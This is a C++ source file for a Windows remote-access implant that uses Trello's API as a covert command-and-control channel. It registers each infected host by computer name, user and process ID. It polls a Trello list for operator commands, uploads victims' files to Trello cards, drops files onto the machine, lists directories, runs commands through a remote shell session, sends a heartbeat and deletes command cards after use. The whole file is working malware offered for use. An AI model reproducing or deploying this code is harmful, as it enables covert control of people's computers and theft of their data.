#include "runtime.h"
#include "terminal.h"
#include "../config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"
#include "../common/file_transfer.h"

#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <atomic>
#include <ctime>
#include <windows.h>
#include <filesystem>
#include <sstream>

std::atomic<int> g_commandPollIntervalSecs{10};

static std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

static std::string GetLocalUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

static std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

static std::string PostSystemConfig(const std::string& sysName,
                                    const std::string& userName,
                                    const std::string& pid) {
    std::string cardName = sysName + "|" + userName + "|" + pid;
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";
}

static void HandleDownload(const std::string& filePath, const std::string& resListId) {
    std::string command = "download " + filePath;
    std::string cardId = CreateTrelloCard(resListId, command);
    if (cardId.empty()) {
        PostResults(command, "Failed to create result card for download.", resListId);
        return;
    }

    std::string attachUrl;
    std::string error;
    if (!UploadFileToTrello(filePath, cardId, attachUrl, error)) {
        PostResults(command, error, resListId);
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardId).c_str());
        return;
    }

    std::cout << "[+] File sync complete. Card ID: " << cardId
              << " First attachment: " << attachUrl << std::endl;
}

static void HandleUpload(const std::string& stagingCardId, const std::string& resListId) {
    std::string command = "upload " + stagingCardId;
    std::string trimmedId = stagingCardId;
    size_t first = trimmedId.find_first_not_of(" \t\r\n");
    size_t last = trimmedId.find_last_not_of(" \t\r\n");
    if (first == std::string::npos) {
        PostResults(command, "Empty staging card id.", resListId);
        return;
    }
    trimmedId = trimmedId.substr(first, last - first + 1);

    std::string originalName;
    if (!GetManifestOriginalName(trimmedId, originalName)) {
        PostResults(command, "Failed to read file manifest from staging card.", resListId);
        return;
    }

    char cwd[MAX_PATH];
    DWORD cwdLen = GetCurrentDirectoryA(MAX_PATH, cwd);
    if (cwdLen == 0 || cwdLen >= MAX_PATH) {
        PostResults(command, "Failed to get current working directory.", resListId);
        return;
    }

    std::string localPath = std::string(cwd) + "\\" + originalName;
    std::string error;
    if (!DownloadCardFile(trimmedId, localPath, error)) {
        PostResults(command, "Download to device failed: " + error, resListId);
        return;
    }

    PostResults(command, "Saved: " + localPath, resListId);
    std::cout << "[+] Inbound file saved: " << localPath << std::endl;
}

namespace fs = std::filesystem;

static void HandleDir(const std::string& dir, const std::string& resListId) {
    std::ostringstream output;

    try {
        fs::path cwd = fs::current_path();
        
        // Streaming a fs::path directly wraps it in quotation marks
        output << "Current working directory: " << cwd << "\n\nContents:\n";

        for (const auto& entry : fs::directory_iterator(cwd)) {
            std::string type = entry.is_directory() ? "[DIR] " : "[FILE] ";
            output << type << entry.path().filename().string() << '\n';
        }
    } catch (const fs::filesystem_error& e) {
        output << "Error: " << e.what() << '\n';
    }

    PostResults("dir " + dir, output.str(), resListId);
}

static void CommandPollingLoop(const std::string& cmdListId, const std::string& resListId) {
    std::cout << "[Thread] Command polling started.\n";
    while (true) {
        std::cout << "[*] Polling for commands on private list...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = UnescapeJson(cardNames[0]);
            std::cout << "[*] Command ID: " << cmdId << ", Name: " << command << std::endl;

            if (command.rfind("!set_poll ", 0) == 0) {
                try {
                    int secs = std::stoi(command.substr(10));
                    if (secs < 1) secs = 1;
                    g_commandPollIntervalSecs = secs;
                    PostResults(command, "Command poll interval set to " + std::to_string(secs) + " seconds.", resListId);
                } catch (...) {
                    PostResults(command, "Invalid interval. Use: !set_poll <seconds>", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession())
                        PostResults("!session_start", "Session started.", resListId);
                    else
                        PostResults("!session_start", "Failed to start session.", resListId);
                } else {
                    PostResults("!session_start", "Session already active.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.", resListId);
                } else {
                    PostResults("!session_stop", "No active session.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("download ", 0) == 0) {
                HandleDownload(command.substr(9), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("upload ", 0) == 0) {
                HandleUpload(command.substr(7), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("dir", 0) == 0) {
                HandleDir(command.substr(3), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                std::string result = FeedCommand(command);
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Terminal session ended unexpectedly]";
                }
                PostResults(command, result, resListId);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(g_commandPollIntervalSecs.load()));
    }
}

static void HeartbeatLoop(const std::string& statusCardId) {
    std::cout << "[Thread] Heartbeat started.\n";
    while (true) {
        std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
        HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[Heartbeat] Updated status card.\n";
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }
}

void RunWorker() {
    std::string sysName  = GetSystemName();
    std::string userName = GetLocalUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        Sleep(5000);
        return;
    }
    std::cout << "[+] Registration card posted: " << myCardId << std::endl;

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            std::string desc = JsonExtractString(cardJson, "desc");
            std::cout << "Description: " << desc << std::endl;
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);

                p2 += 13;
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);

                gotLists = true;
                std::cout << "[+] Received private lists: CMD=" << cmdListId
                          << " RES=" << resListId << std::endl;
            }
        }

        if (!gotLists) {
            std::cout << "[*] Waiting for console to provision lists...\n";
            Sleep(5000);
        }
    }

    std::string deviceKey = sysName + "|" + userName + "|" + pid;

    std::string statusCardId;
    std::string resp = PostResults(deviceKey, "Device has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        std::cerr << "[-] Error: Failed to post status message.\n";
        return;
    }
    std::cout << "[+] Status message posted: " << resp << std::endl;

    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos) {
            statusCardId = resp.substr(pos, end - pos);
        }
    }

    std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
    std::thread heartbeatThread(HeartbeatLoop, statusCardId);
    cmdThread.detach();
    heartbeatThread.detach();

    std::cout << "[+] Both threads running. Main thread will now wait indefinitely...\n";
    while (true) {
        std::this_thread::sleep_for(std::chrono::hours(24));
    }
}
